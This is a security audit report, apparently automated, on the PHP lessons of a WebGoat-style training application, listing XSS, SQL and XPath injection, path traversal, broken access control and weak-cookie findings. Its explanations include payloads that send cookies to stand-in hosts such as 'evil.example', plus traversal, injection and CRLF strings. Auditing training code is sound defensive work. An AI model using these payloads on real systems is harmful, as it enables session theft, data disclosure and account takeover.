
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unsanitized POST parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into the HTML response with no `htmlspecialchars()`/encoding. An attacker can submit a request such as `user=<script>document.location='http://evil/?c='+document.cookie</script>&resource=x` and the payload is reflected verbatim into the page, executing in the victim's browser in the context of the WebGoat origin. This allows session/cookie theft, CSRF-token exfiltration, and arbitrary actions performed as the victim (e.g. completing lessons or changing account settings). The same unescaped `$resource` value is also echoed on line 74 and the string is appended to `htmlContent` (line 87) without sanitization.

### [MEDIUM] Broken access control: regular "user" role granted account_manager permission
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-863
- **Evidence**:
```php
\jf::$RBAC->Permissions->Assign($roleId3, $permId3);
\jf::$RBAC->Permissions->Assign($roleId3, $permId4);
\jf::$RBAC->Permissions->Assign($roleId4, $permId5);
\jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: In the RBAC matrix, the `account_manager` permission (`$permId5`) is assigned both to the `admin` role (`$roleId4`) and to the ordinary `user` role (`$roleId2`), which is bound to user id 101 ("Shivam"). Consequently the authorization check `\jf::Check($resource, $userId)` on line 76 grants a low-privileged user access to the `account_manager` resource, and the lesson is marked complete for any user other than "Mark" (line 79). This is a privilege-escalation / incorrect permission assignment flaw: a normal user can exercise administrative functionality that should be restricted to admins, demonstrating that role-based access control is implemented incorrectly (no separation of duties between roles).

### [LOW] Undefined array index / error disclosure for unknown users
- **File**: `challenges/single/AccessControlMatrix/index.php:70`
- **CWE**: CWE-476
- **Evidence**:
```php
$userRole = \jf::$RBAC->Users->AllRoles($userId);
$userRoleTitle = $userRole[0]['Title'];
```
- **Explanation**: `getUserId()` returns `-1` when the submitted name does not exist in the table, and `AllRoles(-1)` returns an empty array. Accessing `$userRole[0]['Title']` then triggers an undefined-offset notice, whose output (including the absolute server file path in the error message, depending on `display_errors`) is appended to the response. This leaks internal path information and produces inconsistent behavior for invalid input.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization check allows any authenticated user to delete arbitrary accounts
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862 (Missing Authorization) / CWE-284 (Improper Access Control)
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` branch never verifies that the session user holds the `admin` role. The only server-side restriction is "you may not delete yourself". The UI merely hides the Delete button from non-admins (`showScreen2()`), which is a client-side-only control. An attacker who logs in with any low-privilege account (e.g. `larry`/`larry`, or `moe`/`moe`) can simply craft the POST request themselves:
```
POST /challenges/single/BusinessLayerAccessControl
action=Delete&user=7
```
and the `admin` account (id 7, John Wayne) is deleted from `lesson_BusinessLayerAccessControl_users`. The attacker can enumerate and wipe every account in the table, causing full account destruction / denial of service and privilege escalation by removing the administrative accounts. The role is read only to set the "lesson completed" flag, never to gate the destructive operation.

### [MEDIUM] Insecure Direct Object Reference exposes other users' sensitive data (credit card, salary, address)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:205`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```php
private function showScreen3()
{

    $userDetails = $this->getUsers($_POST['user']);

    $this->htmlContent .= "<div class='row'>
            <div class='col-md-6 col-md-offset-1'>
                <table class='table table-striped'>
                    ...
                    <tr>
                        <th>Credit Card</th>
                        <td>$userDetails[cc_no]</td>
                    </tr>
                    <tr>
                        <th>Card Limit</th>
                        <td>$userDetails[cc_limit]</td>
                    </tr>
```
- **Explanation**: The `View` action fetches the record identified by the client-supplied `$_POST['user']` id with no check that it equals the logged-in user or that the requester is entitled to see that record. The employee UI only renders its own id in the `<select>`, but an attacker can post `action=View&user=7` (or any id 1..7) and read every user's street address, city, phone, salary, credit-card number and card limit. This discloses PII and payment-card data of other users to any authenticated low-privilege account.

### [MEDIUM] User passwords stored and compared in cleartext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```php
private function validateLogin($user, $pass)
{
    $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
    return (count($userResult) > 0 ? 1: 0);
}
```
```php
"INSERT INTO ".self::TABLE_NAME.
"(role, first_name, last_name, password, ...) values
('employee', 'Larry', 'Stooge', 'larry', ...
```
- **Explanation**: Passwords are stored verbatim in the database and authentication is a direct plaintext equality comparison. Any read access to the database (SQL injection elsewhere, backup file disclosure, DB user compromise) instantly yields every user's password, and the same passwords are reused across accounts (password == username), enabling trivial credential stuffing. Passwords should be stored with a slow, salted hash (e.g. bcrypt/Argon2) and verified with `password_verify()`.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication: exception during credential check is treated as successful login
- **File**: `challenges/single/FailOpenAuthentication/index.php:76-91`
- **CWE**: CWE-287 (Improper Authentication) / CWE-390 (Detection of Error Condition Without Action)
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The authenticated session is written *before* the credentials are validated (line 76), and the failure path that clears it is only reached when the comparison evaluates normally. Any error raised while evaluating the condition — e.g. omitting the `password` parameter so `$_POST['password']` triggers an "Undefined index" error that the application's error handler converts into an exception, or supplying a `password[]` array so the `==` comparison raises a warning/exception — aborts the `try` block before `deleteSessionData()` runs. The `catch` block then calls `setCompleted(true)` and leaves the previously stored session value in place. Because line 99 only checks whether session data exists, the attacker is subsequently treated as logged in (`showWelcomeMessage()`), i.e. the lesson is marked complete and the protected area is reachable without valid credentials. The error path must fail closed: the session must be invalidated and the request rejected whenever authentication cannot be evaluated.

### [MEDIUM] Reflected XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
<form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
```
- **Explanation**: `$username` originates directly from `$_POST['username']` (line 76/99) and is interpolated into the HTML response with no `htmlspecialchars()`/encoding. An attacker can submit a username such as `<script>fetch('//attacker/steal?c='+document.cookie)</script>`; if the request produces the "logged in" state (which, per the fail-open flaw above, is trivially achievable), the payload is echoed back into the page and executed in the victim's browser, enabling session/cookie theft or arbitrary actions on behalf of the user. The value should be output-encoded (e.g. `htmlspecialchars($username, ENT_QUOTES, 'UTF-8')`).

### [LOW] Hardcoded default credentials used for authentication
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: The authentication secret is a hardcoded, publicly known literal in the source tree. In a real deployment copied from this code, the credential `webgoat/webgoat` would grant access to any account protected by this check. Credentials should be stored in a proper credential store and compared with a constant-time function (`hash_equals()`) against a salted password hash.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Forced Browsing — configuration/admin page reachable without authorization
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425 (Forced Browsing) / CWE-862 (Missing Authorization)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The privileged "configuration" endpoint is gated solely by a client-supplied URL pattern (`__r` ending in `/conf`). There is no server-side authorization check (no session role/permission verification, no allow-list of trusted referrers, no token) before the privileged `showConfig()` action is executed and the lesson is marked complete. Any unauthenticated/unprivileged user who simply guesses or enumerates the predictable path (e.g. `/.../ForcedBrowsing/conf`) reaches the admin configuration page that "can reset the admin password", and the app confirms success by marking the lesson completed. The security decision is entirely derived from the attacker-controlled request parameter, so the protection can be bypassed trivially by appending `/conf` to the request URI. Fix by enforcing an explicit authorization check (session/role check) on the privileged action rather than inferring access from the request path, and by not exposing the admin function on a guessable URL.

## challenges/single/ForgotPassword/index.php

### [HIGH] Password Recovery Based on Guessable Knowledge Without Rate Limiting
- **File**: `challenges/single/ForgotPassword/index.php:73`
- **CWE**: CWE-640
- **Evidence**:
```
if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
    // If the submission is correct
    $this->setCompleted(true);
    ...
    //Show the password
    $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The account-recovery flow authenticates the requester using only two trivially guessable knowledge-based factors — a username (`admin`, a default account name) and a favorite color (`green`, one of a handful of possible values). There is no e-mail/OTP confirmation, no secret token, no ownership verification of the account, and no lockout or attempt throttling (the hints explicitly state "There is no lock out policy in place, brute force your way!"). An attacker can therefore enumerate the tiny keyspace (`admin` × ~10 colors) and the application will disclose the live plaintext password for the account, granting full account takeover without any interaction from the victim.

### [MEDIUM] Hardcoded Password Credential Stored in Source Code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The production credential for the `admin` account is embedded as a class constant in a source file that is served to the web root (the challenge file lives under the web-served `challenges/` tree and is readable via the application). Any user able to read the file, view a directory listing, or obtain the source (e.g. via a `.php~`/backup leak or a source-disclosure bug) recovers the administrator password directly. Storing credentials in code also means the password cannot be rotated without a code change and is exposed to everyone with repository access.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag, enabling JavaScript theft
- **File**: `challenges/single/HTTPOnly/index.php:76`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, true);
```
and (line 60)
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The 7th argument of `setcookie()` is the `httponly` boolean. On line 76 it is explicitly set to `true` (correct), but on line 60 the cookie is first created with `httponly = false`, and the `Secure` and `SameSite` attributes are never set (all remaining parameters are `null`). Because the cookie is (re)issued without the `HttpOnly` attribute, any script running in the page context — e.g. an injected `<script>` payload in the same origin, or content injected through another XSS vector — can read `document.cookie` and exfiltrate the `unique2u` session token to an attacker-controlled host. The absence of `Secure` additionally allows the cookie to be transmitted over plain HTTP, and the absence of `SameSite` permits it to be sent on cross-site requests, facilitating CSRF/session-riding. The cookie should always be issued with `httponly=true`, `secure=true` and an explicit `samesite` policy.

### [LOW] Hardcoded, predictable session cookie value
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-798
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The value written into the `unique2u` cookie is a static, hardcoded string (`SESSION-123456678`) that is identical for every user and every deployment. It is not derived from server-side session state, so it provides no entropy and can be guessed or simply copied from the public source code. An attacker who learns or guesses this value can present it as their own `unique2u` cookie to impersonate another user's session context, bypassing any per-user session binding. Session identifiers should be generated with a cryptographically secure random function (e.g. `random_bytes()`) and validated server-side.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-supplied hidden field trusted for price calculation (parameter tampering / missing server-side validation)
- **File**: `challenges/single/HiddenFields/index.php:65-70`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-472 (External Control of Assumed-Immutable Web Parameter)
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    $amountCharged = $_POST['quantity'] * $_POST['price'];
    $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

    if ($_POST['price'] < 3000) {
        $this->setCompleted(true);
    }
}
```
- **Explanation**: The purchase price is taken verbatim from the client-controlled POST body (the "hidden" `price` field) and is used both to compute the amount charged and to decide whether the lesson/transaction is valid. The server performs no lookup of the real product price, no signature/HMAC over the form data, and no validation that `quantity`/`price` are numeric, positive, or within an allowed range. An attacker simply intercepts the request (Burp/curl/devtools) and rewrites the hidden field, e.g. `quantity=1&price=1`, causing the server to charge $1 instead of the real amount while the completion check `price < 3000` passes. The "hidden" attribute only hides the value in the UI; it provides no integrity guarantee, so the effective price is fully attacker-controlled. The same lack of type validation means non-numeric values (e.g. `price=abc`, or array payloads) are silently coerced to `0`/trigger type-juggling behaviour in the `< 3000` comparison, letting the check be bypassed regardless of the true price. The fix is to derive the price server-side from the product identifier and validate the quantity server-side, never trusting a client-supplied amount.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped `username` parameter
- **File**: `challenges/single/LogSpoofing/index.php:67-73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `username` value is concatenated directly into the HTML response (`$this->htmlContent`) with no output encoding (`htmlspecialchars()`/`htmlentities()` are never applied). Posting `username=<script>alert(document.cookie)</script>` (or an `<img src=x onerror=...>` payload) causes the markup to be rendered and executed in the victim's browser in the context of the application's origin. The `strpos()`/`str_replace()` branch only affects newline handling and does not neutralize HTML metacharacters, so the payload works with or without a trailing `%0a`. The extra `urldecode()` also allows double-encoding to slip past any upstream filtering. Impact: session/cookie theft, CSRF-token exfiltration, and arbitrary actions performed as the victim.

### [MEDIUM] Log injection / log spoofing through unsanitized CRLF in username
- **File**: `challenges/single/LogSpoofing/index.php:67-73`
- **CWE**: CWE-117
- **Evidence**:
```php
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The raw username (including carriage-return and line-feed characters) is appended verbatim to the lesson output that is recorded as the request/log entry. An attacker submitting `Smith%0d%0aLogin Succeeded for username: admin` injects a forged log line, making it appear that a different (e.g. administrative) account authenticated successfully. This corrupts the integrity of audit trails and can be used to frame another user or to hide the attacker's real activity, since downstream log parsers will treat the injected text as a separate, legitimate record. The lesson's own hints confirm the CRLF (`%0d`/`%0a`) injection vector, but no sanitization of CR/LF is performed in the code.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via unparameterized concatenation of `station` parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` value taken directly from `$_POST['station']` (line 106) is concatenated into a raw SQL statement with no escaping, casting, or prepared statement. An attacker can submit `101 OR 1=1` to dump all rows, or use `UNION SELECT` to extract arbitrary data from other tables/columns (e.g. credentials in other lesson tables), and with stacked/UNION-based techniques on permissive drivers can read or modify arbitrary database content. The lesson's own hints confirm the injection point. The value should be bound as an integer parameter (or validated with `intval()`/`is_numeric()` plus a whitelist) instead of concatenated.

### [MEDIUM] Reflected XSS by echoing raw POST input into the page
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is interpolated into the HTML response without any output encoding or escaping. An attacker can craft a form/link that posts a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>`, which is rendered verbatim into the page and executed in the victim's browser in the context of the application origin. This enables session/cookie theft, CSRF-token theft, and phishing. The value must be passed through `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')` before output.

### [LOW] Stored XSS potential from database values rendered without escaping
- **File**: `challenges/single/NumericSQLInjection/index.php:69`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<option value='$stationInfo[station]'>$stationInfo[name]</option>";
```
- **Explanation**: Database-sourced `station`/`name` values are written into HTML attributes and element content without encoding. Because the same table is populated through the injectable `INSERT` path of the lesson (and any other write path), an attacker who can influence a row's `name` value can persist a script payload that executes whenever the station list is rendered (e.g. `<option value='1' onmouseover=alert(1)>x</option>`). Values should be escaped with `htmlspecialchars()` on output.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal allowing arbitrary file read (CWE-22)
- **File**: `challenges/single/PathBasedAccessControl/index.php:87`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly onto the allowed directory with no validation, normalization, or `realpath()`/prefix check. An attacker submits `file=../../../../etc/passwd` (or `....//....//etc/passwd` to defeat naive filters) and the server reads and returns the contents of any file readable by the web server user — e.g. `/etc/passwd`, `../config.php` with database credentials, `../.htpasswd`, or application source/secret files. The check `file_exists()` only tests existence, providing no containment guarantee. This is a full arbitrary file disclosure (and, if the file is writable elsewhere or `php://` wrappers are enabled, potentially remote code execution).

### [MEDIUM] Reflected XSS via unescaped file name and file contents (CWE-79)
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
$this->htmlContent .= file_get_contents($filePath);
$this->htmlContent .= "</pre>";
```
- **Explanation**: Both the attacker-controlled `$fileName` and the raw contents of the read file are concatenated into the HTML response without any output encoding (`htmlspecialchars`). Submitting `file=<script>alert(document.cookie)</script>` (or a filename whose contents contain HTML/JS) injects script into the page context, allowing session/cookie theft, CSRF token exfiltration, and actions performed as the victim. The same unescaped pattern is present at line 77 where directory entries are injected into `<option>` attributes.

## challenges/single/SessionFixation/index.php

### [MEDIUM] Stored XSS via user-supplied "email content" rendered without escaping
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The value of `$_POST['content']` is stored verbatim in the session (`$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']);`, line 79) and later concatenated directly into the page output with no `htmlspecialchars()`/encoding. Any attacker who can get a victim to submit the stage-1 form (e.g. via CSRF, since there is no CSRF token on the form) can persist a payload such as `<script>fetch('//evil.tld/?c='+document.cookie)</script>` into the session. Every subsequent render of stage 2 (and any page that includes the stored value) executes the script in the victim's browser, allowing session/cookie theft or arbitrary actions performed as the victim. Because the value is persisted in the session, the payload is "stored" and fires on every stage-2 view.

### [MEDIUM] Reflected XSS via Host header injected into HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
$anchor = "<a href='?'";
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";

$this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: `$_SERVER['HTTP_HOST']` and `$_SERVER['REQUEST_URI']` are attacker-controlled request headers/values and are interpolated unescaped into an HTML attribute that is written to the response. A request with `Host: '><script>alert(document.cookie)</script>` (or a crafted `REQUEST_URI` containing `'` and markup) breaks out of the `href='...'` attribute and injects arbitrary HTML/JavaScript into the page. This is a reflected XSS that can be triggered by luring a victim to a link pointing at the server with a manipulated Host header (or via a request-smuggling/proxy scenario), enabling cookie theft and CSRF-token exfiltration.

### [LOW] Hardcoded credentials for the lesson account
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Authentication is performed against credentials hardcoded in source (`$_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD`, line 89), with no hashing, no rate limiting and no lockout. Anyone with read access to the repository (or any deployment that reuses these constants) obtains valid credentials, and credential stuffing/brute-force attempts are unrestricted.

## challenges/single/WeakAuthenticationCookie/index.php

### [MEDIUM] Predictable, weakly-encoded authentication cookie allows session forgery
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```php
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The session token is a fully deterministic, reversible transformation (Caesar +1 shift, then string reversal) of `username + "12345"`. There is no server-side random nonce, no HMAC/signature, and no server-side session store. Anyone who knows (or guesses) the algorithm and the hardcoded salt can compute a valid `AuthCookie` for any account, e.g. `encode("alice12345")` yields a cookie that the server accepts at line 95 and treats as an authenticated `alice` session. The token is also trivially reversible to plaintext, so a captured cookie discloses the account name. This is a complete authentication bypass for the application.

### [MEDIUM] Hardcoded cryptographic salt and credentials embedded in source
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: The "salt" used in the cookie derivation is a constant literal `12345` committed to the repository, and the accepted credential pairs (`webgoat/webgoat`, `owasp/owasp`) are hardcoded in the same file. Because the salt provides no entropy and is public, the token space collapses to a handful of computable values; an attacker can enumerate all three valid cookies offline in milliseconds and impersonate any account, including `alice`, which is the privileged account used to mark the lesson complete.

### [LOW] Authentication cookie set without HttpOnly, Secure, or SameSite attributes
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie in HTTPS Session Without 'Secure' Attribute)
- **Evidence**:
```php
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: `setcookie()` is called with no `httponly`, `secure`, or `samesite` options. The session identifier is therefore readable by client-side JavaScript (enabling theft via any XSS sink on the origin) and is transmitted over plaintext HTTP (enabling network interception). Combined with the predictable value, this further weakens the session mechanism.

### [LOW] No CSRF protection on the login/logout form
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:70`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: The state-changing login and logout actions are accepted from any cross-origin POST with no anti-CSRF token and no `SameSite` cookie attribute. An attacker can host a page that auto-submits a form to log a victim in as a known account (login CSRF) or force a logout (denial of session), and the victim's subsequent actions are then performed under the attacker's chosen identity.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection via unsanitized POST parameters in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The `username` and `pass` POST parameters are interpolated directly into the XPath expression with no escaping or parameterization (no `quotexpath()`/prepared-query equivalent). An attacker can break out of the string literal and inject arbitrary XPath predicates, e.g. `username=' or '1'='1` or `pass'] | //employee[position()<=5]/text() | //employee[loginID='x` to manipulate the query. This allows authentication bypass (returning matches for arbitrary credentials), enumeration/exfiltration of the entire XML employee database (login IDs, account numbers, salaries) via injected expressions, and blind XPath injection techniques to extract data character-by-character. Additionally, XPath expressions in SimpleXML/libxml can be abused for denial of service (expensive recursive queries) and, depending on the XML backend, may trigger file access through `document()`/external entity resolution. The fix is to escape input with `quotexpath()` or, preferably, use a parameterized approach and compare values outside the XPath string.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized `pin` parameter
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The raw `$_POST['pin']` value is interpolated into the HTML response with no output encoding (no `htmlspecialchars()`/`htmlentities()`). The validation only rejects the value when it *is* numeric with length 3 — any non-numeric input (e.g. `<script>alert(1)</script>`) fails the `is_numeric()` check and is therefore reflected verbatim into the page. An attacker can craft a POST form/link such as `submit=1&pin=<script>fetch('//evil/?c='+document.cookie)</script>` and trick a victim into submitting it; the injected script then executes in the victim's browser in the context of the WebGoat origin, allowing theft of the session cookie (JSESSIONID), access to authenticated pages, or manipulation of the credit-card form fields referenced in the lesson hints. The fix is to escape output, e.g. `htmlspecialchars($pin, ENT_QUOTES, 'UTF-8')`.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$allMessages = $this->getMessages();
if ($allMessages) {     //If there are some messages
    foreach ($allMessages as $message) {
        $this->htmlContent .= "<li>$message[message]</li>";
    }
}
```
- **Explanation**: The message submitted through `$_POST['message']` (line 65) is persisted verbatim into the `lesson_XSS2_messages` table by `addMessage()` (parameterized, so no SQLi) and later rendered into the HTML response with **no output encoding, escaping, or sanitization** (`htmlspecialchars`/`htmlentities` are never applied). Any attacker who can post a message — including a low-privileged or anonymous user, or a victim lured into submitting content on a shared/cross-user view — can store a payload such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` or `<img src=x onerror=fetch('//evil.example/'+document.cookie)>`. The payload is then executed in the browser of every user (including the instructor/admin) who views the lesson page, allowing session/cookie theft, CSRF-token exfiltration, and account takeover of the admin session. The lesson's own hints ("Enter a javascript in message") confirm the sink is intended to be exploitable, but as shipped the code contains no mitigation at the rendering sink.

## challenges/single/XSS3/index.php

### [HIGH] Reflected XSS via unsanitized `message` parameter
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The attacker-controlled `$_POST['message']` value is taken verbatim from the request body and handed to `addMessage()` with no output encoding, HTML escaping, or validation. `addMessage()` only appends the raw string to the lesson's message collection, which is later rendered into the lesson page HTML (the same message list used for the lesson's feedback/`success` flow). Consequently, posting `message=<script>alert(document.cookie)</script>` (or an `<img src=x onerror=...>` payload) causes the payload to be echoed back into the response body and executed in the victim's browser in the context of the application's origin. This allows session/cookie theft, CSRF-token exfiltration, and acting as the victim (e.g. forging lesson submissions or administrative actions) if the application relies on cookie-based session state. The lesson's own hints confirm the intended sink is client-side, but the server-side reflection of the same parameter is an independent, exploitable reflected-XSS vector that must be fixed by HTML-encoding the value before it is stored/displayed (e.g. `htmlspecialchars($message, ENT_QUOTES, 'UTF-8')`).
